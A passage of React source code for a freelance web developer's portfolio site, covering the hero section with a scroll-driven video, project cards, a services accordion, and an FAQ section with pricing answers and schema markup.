  const vw = typeof window !== "undefined" ? window.innerWidth : 0;
  const vh = typeof window !== "undefined" ? window.innerHeight : 0;
  const lerp = (a, b, t) => a + (b - a) * t;
  const videoBox = !slot
    ? null
    : pinDone
      // Pin released: hold fullscreen and scroll away with the page 1:1.
      ? { top: PIN_LENGTH - scrollY, left: 0, width: vw, height: vh, radius: 0 }
      : {
          top: lerp(slot.top, 0, progress),
          left: lerp(slot.left, 0, progress),
          width: lerp(slot.w, vw, progress),
          height: lerp(slot.h, vh, progress),
          radius: lerp(10, 0, progress),
        };
  const hasVideo = Boolean(videoBox);
  useEffect(() => {
    if (!hasVideo || !heroVideoRef.current) return;
    const video = heroVideoRef.current;
    const startPlayback = () => {
      video.muted = true;
      video.play().catch(() => {});
    };
    if (video.readyState >= 2) startPlayback();
    else video.addEventListener("loadeddata", startPlayback, { once: true });
    return () => video.removeEventListener("loadeddata", startPlayback);
  }, [hasVideo]);
  useEffect(() => { const t = setTimeout(() => setVis(true), 150); return () => clearTimeout(t); }, []);

  return (
    // Outer wrapper is taller than the viewport by PIN_LENGTH â€” that extra
    // height is the scroll distance the pin consumes. No overflow:hidden here,
    // it would break position:sticky on the inner element.
    <section id="hero" style={{
      position: "relative",
      height: isMobile ? "auto" : `calc(88vh + ${PIN_LENGTH}px)`,
    }}>
    <div style={{
      position: isMobile ? "relative" : "sticky", top: 0,
      minHeight: isMobile ? "auto" : "88vh",
      display: "flex", flexDirection: "column",
      justifyContent: "space-between",
      padding: "clamp(96px,8vh,112px) clamp(20px,3.5vw,60px) 56px",
      overflow: "hidden",
    }}>
      {/* Invisible slot â€” marks where the docked video sits in the hero layout.
          Measured once (and on resize) so the fixed video knows its home. */}
      {!isMobile && (
        <div
          ref={videoSlotRef}
          aria-hidden="true"
          style={{
            position: "absolute", top: "clamp(159px,9vw,100px)", right: "clamp(20px,5vw,60px)",
            width: "clamp(160px,13.5vw,230px)", height: "clamp(85px,7.2vw,125px)",
            pointerEvents: "none", visibility: "hidden",
          }}
        />
      )}

      {/* Project preview video â€” geometry is driven straight off scroll
          position, with no CSS transition, so it tracks the scrub exactly. */}
      {!isMobile && videoBox && (
        <div
          onMouseEnter={() => setVideoHov(true)}
          onMouseLeave={() => setVideoHov(false)}
          style={{
            position: "fixed",
            top: videoBox.top, left: videoBox.left,
            width: videoBox.width, height: videoBox.height,
            borderRadius: videoBox.radius, overflow: "hidden",
            border: progress > 0.02 ? "none" : "1px solid rgba(255,255,255,0.28)",
            zIndex: progress > 0 ? 20 : 2,
            opacity: vis ? 1 : 0,
            willChange: "top, left, width, height",
            transition: "opacity 1s cubic-bezier(0.16,1,0.3,1) 0.3s",
          }}
        >
          <video
            ref={heroVideoRef}
            src="https://res.cloudinary.com/jj8ju519/video/upload/v1791715047/Hero_Section.mp4"
            autoPlay loop playsInline muted={videoMuted} preload="metadata"
            poster="/new%20projects.jpg"
            style={{ width: "100%", height: "100%", objectFit: "cover", display: "block" }}
          />
          <button
            onClick={() => setVideoMuted(m => !m)}
            aria-label={videoMuted ? "Unmute video" : "Mute video"}
            style={{
              position: "absolute", top: "50%", left: "50%", transform: "translate(-50%,-50%)",
              width: 34, height: 34, borderRadius: "50%",
              background: "rgba(2,6,10,0.65)", border: "1px solid rgba(255,255,255,0.4)",
              display: "flex", alignItems: "center", justifyContent: "center",
              color: "#eef2f6", cursor: "pointer",
              opacity: videoHov ? 1 : 0, pointerEvents: videoHov ? "auto" : "none",
              transition: "opacity 0.25s ease",
            }}
          >
            {videoMuted ? (
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="M11 5 6 9H2v6h4l5 4V5z" strokeLinejoin="round" />
                <line x1="23" y1="9" x2="17" y2="15" strokeLinecap="round" />
                <line x1="17" y1="9" x2="23" y2="15" strokeLinecap="round" />
              </svg>
            ) : (
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="M11 5 6 9H2v6h4l5 4V5z" strokeLinejoin="round" />
                <path d="M19.07 4.93a10 10 0 010 14.14M15.54 8.46a5 5 0 010 7.07" strokeLinecap="round" />
              </svg>
            )}
          </button>
        </div>
      )}

      {/* Profile photo â€” sits directly left of the video, same top, small gap
          between them. Tweak the numbers freely in DevTools. */}
      {!isMobile && showProfilePhoto && (
        <div style={{
          position: "absolute",
          // photo bottom lines up with the headline baseline (the "." of SYSTEMS.)
          top: "calc(159px + 1.88 * clamp(44px,10vw,124px) - clamp(130px,13vw,180px))",
          left: "calc(100% - clamp(20px,5vw,60px) - 480px)",
          width: "clamp(130px,13vw,180px)", height: "clamp(130px,13vw,180px)",
          zIndex: 2,
          opacity: vis ? 1 : 0, transform: vis ? "none" : "translateY(-20px)",
          transition: "all 1s cubic-bezier(0.16,1,0.3,1) 0.4s",
        }}>
          <img
            src={aqibPhoto}
            alt="Aqib Faraz"
            style={{
              width: "100%", height: "100%", display: "block",
              objectFit: "cover", objectPosition: "top center",
            }}
          />
          {/* light black overlay */}
          <div style={{
            position: "absolute", inset: 0,
            background: "rgba(0,0,0,0.3)", pointerEvents: "none",
          }} />
        </div>
      )}

      {/* Top block: badge + headline + role. No interactive content in here â€”
          pointerEvents:none stops its empty right-hand space from blocking the
          video/photo/button that sit over it. maxWidth is wide enough for
          "Data. Systems." to stay on one line but capped so it doesn't reach
          under the video/photo column on the right. */}
      <div style={{
        position: "relative", zIndex: 2, pointerEvents: "none",
        maxWidth: isNarrowDesktop ? "72vw" : "min(86vw, 1440px)",
        opacity: vis ? 1 : 0,
        transform: vis ? "none" : "translateY(44px)",
        transition: "all 1.1s cubic-bezier(0.16,1,0.3,1)",
      }}>
        {/* Badge */}
        <div style={{
          display: "flex", alignItems: "center", gap: 14, marginBottom: 28,
          opacity: vis ? 1 : 0, transition: "opacity 0.9s ease 0.25s",
        }}>
          <span style={{ width: 36, height: 1, background: "rgba(255,255,255,0.4)", display: "inline-block", flexShrink: 0 }} />
          <span style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 600,
            fontSize: "clamp(10px,1.1vw,12px)",
            letterSpacing: "0.14em", color: "rgba(255,255,255,0.55)", textTransform: "uppercase",
          }}>Remote - Available Now</span>
        </div>

        {/* Headline */}
        <h1 style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif",
          fontSize: "clamp(44px,11vw,176px)", fontWeight: 800,
          lineHeight: 0.9, color: "#eef2f6",
          margin: "0 0 clamp(18px,2vw,28px)", letterSpacing: "-0.035em",
          textTransform: "uppercase",
        }}>
          <span style={{
            position: "absolute",
            width: 1,
            height: 1,
            padding: 0,
            margin: -1,
            overflow: "hidden",
            clip: "rect(0, 0, 0, 0)",
            whiteSpace: "nowrap",
            border: 0,
          }}>Aqib Faraz - Software, Data &amp; Systems Developer</span>
          <span style={{
            display: "block",
            opacity: vis ? 1 : 0, transform: vis ? "none" : "translateX(-28px)",
            transition: "all 0.95s cubic-bezier(0.16,1,0.3,1) 0.1s",
          }} aria-hidden="true">Software.</span>
          <span style={{
            display: "block",
            opacity: vis ? 1 : 0, transform: vis ? "none" : "translateX(-28px)",
            transition: "all 0.95s cubic-bezier(0.16,1,0.3,1) 0.22s",
          }} aria-hidden="true">Data. Systems.</span>
        </h1>

        {/* Rotating role */}
        <div style={{
          position: "relative", top: -6,
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 600,
          fontSize: "clamp(13px,1.6vw,18px)",
          color: "rgba(255,255,255,0.5)",
          height: 28, whiteSpace: "nowrap", overflow: "hidden",
          opacity: vis ? 1 : 0, transition: "opacity 0.9s ease 0.4s",
        }}>
          {typed}
        </div>
      </div>

      {isMobile && (
        <div style={{
          position: "relative", zIndex: 2, width: "100%", height: "clamp(190px,48vw,310px)",
          margin: "clamp(18px,4vw,30px) 0 clamp(20px,5vw,36px)",
          overflow: "hidden", borderRadius: 4, background: "#02060a",
        }}>
          <video
            src="https://res.cloudinary.com/jj8ju519/video/upload/v1791715047/Hero_Section.mp4"
            autoPlay loop playsInline muted
            style={{ width: "100%", height: "100%", objectFit: "cover", display: "block" }}
          />
        </div>
      )}

      {/* Bottom block: trust row (left) + paragraph & CTAs (right) */}
      <div style={{
        position: "relative", top: -8, zIndex: 2,
        display: "flex", alignItems: "flex-end", justifyContent: "space-between",
        flexWrap: "wrap", gap: "36px 40px",
        opacity: vis ? 1 : 0,
        transform: vis ? "none" : "translateY(30px)",
        transition: "all 1.1s cubic-bezier(0.16,1,0.3,1) 0.25s",
      }}>
        {/* Trust row */}
        <div style={{ display: "flex", alignItems: "center", gap: 16 }}>
          <div style={{ display: "flex" }}>
            {["/Feedbackimg1.webp", "/feedbackimg2.webp"].map((src, i) => (
              <span key={src} style={{
                width: 42, height: 42, borderRadius: "50%", overflow: "hidden",
                display: "block", background: "transparent",
                marginLeft: i === 0 ? 0 : -12,
              }}>
                <img src={src} alt="Client feedback" style={{
                  width: "100%", height: "100%", display: "block",
                  objectFit: "cover", transform: "scale(1.38)",
                }} />
              </span>
            ))}
          </div>
          <div>
            <div style={{ display: "flex", gap: 2, marginBottom: 4 }}>
              {Array.from({ length: 5 }).map((_, i) => (
                <svg key={i} width="16" height="16" viewBox="0 0 24 24" fill="#ff3b30">
                  <path d="M12 .587l3.668 7.568 8.332 1.151-6.064 5.828 1.48 8.279L12 19.771l-7.416 3.642 1.48-8.279L0 9.306l8.332-1.151z" />
                </svg>
              ))}
            </div>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 500,
              fontSize: "clamp(11px,1.1vw,13px)",
              letterSpacing: "0.01em", color: "rgba(255,255,255,0.5)",
            }}>Trusted by 150+ clients</div>
          </div>
        </div>

        {/* Paragraph + CTAs */}
        <div style={{ maxWidth: 480 }}>
          <p style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(13px,1.3vw,16px)", lineHeight: 1.8,
            color: "rgba(255,255,255,0.45)",
            margin: "0 0 22px",
          }}>
            I build web platforms, automation pipelines, and full-stack products
            solving real business problems with clean, reliable code. Remote-first,
            working with clients across the USA &amp; Europe.
          </p>
          <div style={{ display: "flex", alignItems: "center", gap: 16, flexWrap: "wrap" }}>
            <a href="#work" style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
              fontSize: "clamp(12px,1.2vw,13px)", letterSpacing: "0.02em",
              textTransform: "uppercase", background: "#eef2f6", color: "#02060a",
              padding: "16px clamp(28px,3vw,38px)", textDecoration: "none",
              borderRadius: 999, transition: "opacity 0.2s",
            }}
              onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
            >View Portfolio</a>
            <a href="#work" aria-label="Scroll to work" style={{
              display: "inline-flex", alignItems: "center", justifyContent: "center",
              width: 52, height: 52, borderRadius: "50%",
              border: "1px solid rgba(255,255,255,0.22)", color: "#eef2f6",
              transition: "all 0.25s ease", flexShrink: 0,
            }}
              onMouseEnter={e => { e.currentTarget.style.background = "#eef2f6"; e.currentTarget.style.color = "#02060a"; }}
              onMouseLeave={e => { e.currentTarget.style.background = "transparent"; e.currentTarget.style.color = "#eef2f6"; }}
            >
              <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
              </svg>
            </a>
          </div>
        </div>
      </div>

      <div style={{
        position: "absolute", bottom: 0, left: 0, right: 0, height: 100,
        background: "linear-gradient(to top, #02060a, transparent)",
        zIndex: 1, pointerEvents: "none",
      }} />
      </div>
    </section>
  );
}


// â”€â”€â”€ WORK â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Cover image at rest; the clip fades in and plays on hover. Video only starts
// loading once hovered, so three clips don't all download on page load.
function WorkCard({ p, i, inView }) {
  const [hov, setHov] = useState(false);
  const videoRef = useRef(null);

  useEffect(() => {
    const v = videoRef.current;
    if (!v) return;
    if (hov) { v.play().catch(() => {}); }
    else { v.pause(); v.currentTime = 0; }
  }, [hov]);

  return (
    <a
      href={p.href || "#"}
      target={p.href && p.href !== "#" ? "_blank" : undefined}
      rel="noreferrer"
      onMouseEnter={() => setHov(true)}
      onMouseLeave={() => setHov(false)}
      style={{
        // No fixed ratio â€” the cover image sets the height, so each card ends
        // at its own natural size and the columns stagger by themselves.
        position: "relative",
        overflow: "hidden", background: "#0c0f12",
        display: "block", textDecoration: "none",
        // keep a card from being split across two columns
        breakInside: "avoid", WebkitColumnBreakInside: "avoid",
        marginBottom: "clamp(8px,1vw,14px)",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(24px)",
        transition: `opacity 0.7s ease ${i * 0.08}s, transform 0.7s ease ${i * 0.08}s`,
      }}
    >
      {/* In normal flow â€” this image is what gives the card its height */}
      <img
        src={p.image}
        alt={p.title}
        style={{
          display: "block", width: "100%", height: "auto",
          transform: hov ? "scale(1.04)" : "scale(1)",
          opacity: hov ? 0 : 1,
          transition: "transform 0.6s ease, opacity 0.4s ease",
        }}
      />
      {hov && (
        <video
          ref={videoRef}
          src={p.video}
          muted loop playsInline preload="none"
          style={{
            position: "absolute", inset: 0, width: "100%", height: "100%",
            objectFit: "cover",
          }}
        />
      )}
      <div style={{
        position: "absolute", inset: 0,
        background: "linear-gradient(to top, rgba(0,0,0,0.75) 0%, rgba(0,0,0,0.1) 45%, transparent 70%)",
      }} />
      <div style={{
        position: "absolute", left: 20, right: 20, bottom: 18,
        display: "flex", alignItems: "flex-end", justifyContent: "space-between",
        gap: 12,
      }}>
        <div style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 500,
          fontSize: "clamp(18px,2vw,26px)", color: "#eef2f6", letterSpacing: "0.01em",
        }}>{p.title}</div>
        <div style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(11px,1vw,14px)", color: "rgba(255,255,255,0.6)",
          textAlign: "right", lineHeight: 1.35,
        }}>
          {p.category}<br />{p.type}
        </div>
      </div>
    </a>
  );
}

// â”€â”€â”€ SERVICES â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Accordion list. `items` / `image` per service are still to be filled in â€”
// a row with no items just shows the CTA when opened.
const SERVICES_LIST = [
  {
    id: "01", title: "Website development", href: "#become-client",
    video: "/web%20development.mp4",
    items: [
      { label: "Angular Website Development" },
      { label: "Laravel Website Development" },
      { label: "Node.js Website Development" },
      { label: "React Website Development" },
      { label: "Vue.js Website Development" },
      { label: "WordPress Website Development" },
    ],
  },
  {
    id: "02", title: "Branding and design", href: "#become-client",
    video: "/branding-and-design.mp4",
    items: [
      { label: "Logo & Brand Guidelines" },
      { label: "Landing Page Design" },
      { label: "Online Store Design" },
      { label: "Custom Website Design" },
      { label: "UI/UX Website Design" },
    ],
  },
  {
    id: "03", title: "CRM system", href: "#become-client",
    image: "/service-crm.webp",
    items: [
      { label: "Automotive Industry" },
      { label: "Real Estate Agency" },
      { label: "Outsourcing Company" },
      { label: "Building company" },
      { label: "Client Database Management" },
      { label: "Manufacturing" },
      { label: "Online Store" },
      { label: "Cafes & Restaurants" },
      { label: "Call Center" },
      { label: "Delivery Service" },
      { label: "Landing Page" },
      { label: "Logistics Company" },
      { label: "Store" },
    ],
  },
  {
    id: "04", title: "E-commerce", href: "#become-client",
    image: "/E-commer.webp",
    items: [
      { label: "E-commerce Website Development" },
      { label: "OpenCart Website Development" },
      { label: "Shopify Website Development" },
    ],
  },
  { id: "05", title: "Landing page", items: [], video: "/Landingpage.mp4", href: "#become-client" },
  { id: "06", title: "Website support", items: [], video: "/Sitesupport.mp4", href: "#become-client" },
  { id: "07", title: "Redesign", items: [], image: "/redesign.webp", href: "#become-client" },
  {
    id: "08", title: "Application development", href: "#become-client",
    image: "/service-app-dev-1.webp",
    items: [
      { label: "Android Apps" },
      { label: "iOS Apps" },
    ],
  },
  { id: "09", title: "Search engine optimisation", items: [], video: "/SEO.mp4", href: "#become-client" },
];

function ServiceRow({ s, open, onToggle }) {
  const [hov, setHov] = useState(false);
  return (
    <div style={{ borderTop: "1px solid rgba(255,255,255,0.14)" }}>
      <button
        onClick={onToggle}
        onMouseEnter={() => setHov(true)}
        onMouseLeave={() => setHov(false)}
        aria-expanded={open}
        style={{
          width: "100%", border: "none", cursor: "pointer",
          display: "flex", alignItems: "center", gap: "clamp(16px,2.5vw,40px)",
          padding: "clamp(20px,2.6vw,36px) 0",
          textAlign: "left",
          color: open || hov ? "#eef2f6" : "rgba(255,255,255,0.75)",
          background: "transparent",
          transition: "color 0.25s ease",
        }}
      >
        {/* arrow: diagonal when closed, straight down when open */}
        {/* points straight down when open â€” and on hover, so it reads as clickable */}
        <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="currentColor"
          strokeWidth="1.4" style={{
            flexShrink: 0,
            transform: open || hov ? "rotate(-45deg)" : "none",
            transition: "transform 0.35s cubic-bezier(0.25,1,0.5,1)",
          }}>
          <path d="M6 6l12 12M18 8v10H8" strokeLinecap="round" strokeLinejoin="round" />
        </svg>
        <span style={{
          flex: 1,
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(22px,3vw,42px)", letterSpacing: "-0.01em",
        }}>{s.title}</span>
        <span style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(14px,1.4vw,20px)", color: "rgba(255,255,255,0.75)",
        }}>{s.id}</span>
        {/* tick marks; the leading one grows into a solid bar on hover/open */}
        <span style={{ display: "flex", alignItems: "center", gap: 5, flexShrink: 0 }} aria-hidden="true">
          <span style={{
            width: 1,
            height: open || hov ? "clamp(30px,3.2vw,48px)" : "clamp(12px,1.3vw,18px)",
            background: open || hov ? "#eef2f6" : "rgba(255,255,255,0.45)",
            display: "block", transition: "height 0.25s ease, background 0.25s ease",
          }} />
          {Array.from({ length: 8 }).map((_, i) => (
            <span key={i} style={{
              width: 1, height: "clamp(12px,1.3vw,18px)",
              background: "rgba(255,255,255,0.45)", display: "block",
            }} />
          ))}
        </span>
      </button>

      {open && (
        <div style={{
          display: "flex", flexWrap: "wrap", gap: "clamp(24px,3vw,56px)",
          padding: "0 0 clamp(32px,4vw,56px)",
        }}>
          {/* items at the top, CTA pinned to the bottom so it lines up with the
              bottom edge of the media on the right */}
          <div style={{
            flex: "1 1 420px", minWidth: 280,
            display: "flex", flexDirection: "column", justifyContent: "space-between",
          }}>
            {s.items.length > 0 && (
              <div style={{
                display: "grid", gridTemplateColumns: "repeat(auto-fit,minmax(200px,1fr))",
                gap: "clamp(12px,1.4vw,20px) clamp(24px,3vw,48px)",
              }}>
                {s.items.map(it => (
                  <a key={it.label} href={it.href || s.href} style={{
                    display: "flex", alignItems: "flex-start", gap: 10,
                    fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
                    fontSize: "clamp(14px,1.3vw,18px)", lineHeight: 1.45,
                    color: "rgba(255,255,255,0.8)", textDecoration: "none",
                    transition: "opacity 0.2s",
                  }}
                    onMouseEnter={e => e.currentTarget.style.opacity = "0.6"}
                    onMouseLeave={e => e.currentTarget.style.opacity = "1"}
                  >
                    <span style={{
                      width: 5, height: 5, borderRadius: "50%", marginTop: 8,
                      border: "1px solid rgba(255,255,255,0.5)", flexShrink: 0,
                    }} />
                    {it.label}
                  </a>
                ))}
              </div>
            )}
            {/* marginTop:auto keeps the CTA at the bottom even when a service
                has no items above it */}
            <div style={{ display: "flex", alignItems: "center", gap: 12, marginTop: "auto", paddingTop: "clamp(28px,3.5vw,52px)" }}>
              <a href={s.href} style={{
                fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
                fontSize: "clamp(11px,1.1vw,13px)", letterSpacing: "0.04em",
                textTransform: "uppercase", background: "#eef2f6", color: "#02060a",
                borderRadius: 999, padding: "clamp(14px,1.4vw,20px) clamp(24px,2.4vw,34px)",
                textDecoration: "none", transition: "opacity 0.2s",
              }}
                onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
                onMouseLeave={e => e.currentTarget.style.opacity = "1"}
              >View Service Details</a>
              <a href={s.href} aria-label={`${s.title} details`} style={{
                display: "inline-flex", alignItems: "center", justifyContent: "center",
                width: "clamp(44px,3.6vw,56px)", height: "clamp(44px,3.6vw,56px)",
                borderRadius: "50%", background: "#eef2f6", color: "#02060a", flexShrink: 0,
                transition: "opacity 0.2s",
              }}
                onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
                onMouseLeave={e => e.currentTarget.style.opacity = "1"}
              >
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8">
                  <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
                </svg>
              </a>
            </div>
          </div>

          {s.video ? (
            <video src={s.video} autoPlay muted loop playsInline style={{
              flex: "1 1 380px", maxWidth: "min(100%, 620px)",
              height: "clamp(220px,26vw,380px)", objectFit: "cover", display: "block",
            }} />
          ) : s.image ? (
            <img src={s.image} alt={s.title} style={{
              flex: "1 1 380px", maxWidth: "min(100%, 620px)",
              height: "clamp(220px,26vw,380px)", objectFit: "cover", display: "block",
            }} />
          ) : null}
        </div>
      )}
    </div>
  );
}

// â”€â”€â”€ FAQ â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Answers are placeholders â€” send the real copy and I'll drop it in.
const FAQS = [
  { q: "What is the price for development?", a: "It depends on what you need built. A business or portfolio website usually starts at $ 200, an online store at $ 400 and a CRM or custom web application at $ 600. Mobile apps start at $ 600. These are starting points, since every project has its own requirements. Once I understand what you want, I send a fixed quote with everything itemized, so there are no surprises later." },
  { q: "What terms do I offer?", a: "Before any work starts, we agree on the scope, deliverables and timeline in writing. Payment is split into milestones, normally 25% upfront and the rest as the work progresses or on delivery. You get the full source code and complete ownership once the final payment is made. Each project includes [2] rounds of revisions, and I am happy to sign an NDA if you need one. I also send regular updates, so you always know where things stand." },
  { q: "What am I offering for website promotion?", a: "I set up your website so search engines can find and understand it. That covers page speed, clean code, mobile friendliness, meta tags, schema markup and keyword research for your pages. I also connect Google Search Console and Google Analytics so you can see where your visitors come from. On top of that, I make sure links to your site look good when shared on social media, and I design pages so visitors are guided toward contacting you or buying." },
  { q: "How do I estimate the cost?", a: "The estimate depends on a few things: how many pages or screens you need, which features are involved (payments, user accounts, dashboards, automation, third-party integrations), how custom the design is, and how quickly you need it done. Send me your requirements and I will reply with a detailed estimate, usually within 24 hours." },
  { q: "What services does my support service provide?", a: "After your site goes live, I stay available to fix bugs, apply security updates, take backups, keep an eye on performance, and make content or feature changes when you need them. I can also help with hosting and domain issues. Every project includes [30] days of free support after launch. After that, you can choose a monthly maintenance plan starting at $100  per month, or just contact me whenever something comes up." },
  { q: "What is the difference between a custom solution and a ready-made solution?", a: "A ready-made solution, such as a template or a pre-built platform, is cheaper and faster to launch, but you are limited to what it offers. A custom solution is built around your business, so the design is unique and the features match how you actually work. It costs more upfront and takes longer, but it grows with you and does not hold you back later.", table: [
    ["Feature", "Custom Solution", "Ready-Made Solution"],
    ["Cost", "Higher upfront", "Lower upfront"],
    ["Design", "Unique and built around your brand", "Template based"],
    ["Features", "Exactly what your business needs", "Limited to what the template offers"],
    ["Scalability", "Grows with your business", "Can become restrictive"],
    ["Launch time", "Takes longer", "Much faster"],
    ["Best for", "Growing businesses and unique workflows", "Startups and tight budgets"],
  ], closing: "Not sure which one suits you? Tell me about your project and I will give you an honest recommendation." },
  { q: "How is the website development process conducted?", a: "Every project follows the same steps, so you always know what comes next.", steps: [
    "Discovery: We talk about your goals, your audience and what you need.",
    "Proposal: You receive the scope, timeline and quote.",
    "Design: I prepare the layout and visual direction for your approval.",
    "Development: I build the site with the technology that fits best, such as React, Node.js or Shopify, and share progress along the way.",
    "Testing: I check it on different browsers and devices, and test speed and security.",
    "Launch: I handle deployment, domain and hosting setup, and basic SEO.",
    "Support: I stay available after launch for fixes and updates.",
  ] },
];

const FAQ_SCHEMA = {
  "@context": "https://schema.org",
  "@type": "FAQPage",
  mainEntity: FAQS.map(item => ({
    "@type": "Question",
    name: item.q,
    acceptedAnswer: {
      "@type": "Answer",
      text: [
        item.a,
        item.table && item.table.slice(1).map(row => `${row[0]}: ${row[1]} | ${row[2]}`).join("; "),
        item.closing,
        item.steps && item.steps.join(" "),
      ].filter(Boolean).join(" "),
    },
  })),
};

function FAQAccordion({ item, index, open, onToggle }) {
  const [hov, setHov] = useState(false);
  const answerId = `faq-answer-${index}`;
  return (
    <div style={{ borderTop: "1px solid rgba(255,255,255,0.14)" }}>
      <button
        type="button"
        onClick={onToggle}
        onMouseEnter={() => setHov(true)}
        onMouseLeave={() => setHov(false)}
        aria-expanded={open}
        aria-controls={answerId}
        style={{
          width: "100%", background: "none", border: "none", cursor: "pointer",
          display: "flex", alignItems: "center", justifyContent: "space-between",
          gap: 20, padding: "clamp(18px,2.2vw,30px) 0", textAlign: "left",
          color: open || hov ? "#eef2f6" : "rgba(255,255,255,0.85)",
          transition: "color 0.25s ease",
        }}
      >
        <span style={{
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
          fontSize: "clamp(14px,1.3vw,19px)", letterSpacing: "0.01em",
        }}>{item.q}</span>
        <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor"
          strokeWidth="1.4" style={{
            flexShrink: 0,
            transform: open || hov ? "rotate(-45deg)" : "none",
            transition: "transform 0.35s cubic-bezier(0.25,1,0.5,1)",
          }}>
          <path d="M6 6l12 12M18 8v10H8" strokeLinecap="round" strokeLinejoin="round" />
        </svg>
      </button>
      <div id={answerId} role="region" aria-hidden={!open} style={{
        display: "grid", gridTemplateRows: open ? "1fr" : "0fr",
        opacity: open ? 1 : 0,
        transition: "grid-template-rows 0.4s ease, opacity 0.25s ease",
      }}>
        <div style={{ overflow: "hidden" }}>
          <div style={{
            padding: "0 0 clamp(20px,2.4vw,32px)", maxWidth: 840,
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(14px,1.25vw,17px)", lineHeight: 1.7,
            color: "rgba(255,255,255,0.6)",
          }}>
            <p style={{ margin: 0 }}>{item.a}</p>
            {item.table && <div style={{ overflowX: "auto", marginTop: 24 }}>
              <table style={{ width: "100%", minWidth: 620, borderCollapse: "collapse", textAlign: "left" }}>
                <thead><tr>{item.table[0].map(cell => <th key={cell} style={{ padding: "12px 14px", color: "#eef2f6", borderBottom: "1px solid rgba(255,255,255,0.2)", fontWeight: 700 }}>{cell}</th>)}</tr></thead>
                <tbody>{item.table.slice(1).map(row => <tr key={row[0]}>{row.map(cell => <td key={cell} style={{ padding: "12px 14px", borderBottom: "1px solid rgba(255,255,255,0.1)", verticalAlign: "top" }}>{cell}</td>)}</tr>)}</tbody>
              </table>
            </div>}
            {item.closing && <p style={{ margin: "24px 0 0" }}>{item.closing}</p>}
            {item.steps && <ol style={{ margin: "18px 0 0 22px", padding: 0 }}>{item.steps.map(step => <li key={step} style={{ paddingLeft: 6, marginBottom: 8 }}>{step}</li>)}</ol>}
          </div>
        </div>
      </div>
    </div>
  );
}

function Faq({ onOpenContact }) {
  const [ref, inView] = useInView();
  const [open, setOpen] = useState(null);
  return (
    <section id="faq" style={{ padding: "clamp(60px,8vw,120px) clamp(20px,5vw,60px)" }}>
      <div ref={ref} style={{
        display: "flex", flexWrap: "wrap", gap: "clamp(24px,3vw,56px)",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        {/* Left card */}
        <div style={{
          flex: "1 1 300px", minWidth: 280, background: "#0c0f12",
          padding: "clamp(28px,3.4vw,48px)",
          display: "flex", flexDirection: "column", justifyContent: "space-between",
          gap: "clamp(48px,7vw,120px)",
        }}>
          <div>
            <div style={{
              width: "clamp(64px,6vw,96px)", height: "clamp(64px,6vw,96px)",
              borderRadius: "50%", background: "#eef2f6", color: "#02060a",
              display: "flex", alignItems: "center", justifyContent: "center",
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 800,
              fontSize: "clamp(20px,2vw,30px)", letterSpacing: "-0.02em",
              marginBottom: "clamp(24px,3vw,44px)",
            }}>AF.</div>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
              fontSize: "clamp(26px,3vw,44px)", letterSpacing: "-0.01em",
              color: "#eef2f6",
            }}>Let&rsquo;s talk</div>
          </div>

          <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
            <button type="button" onClick={() => onOpenContact("left")} style={{
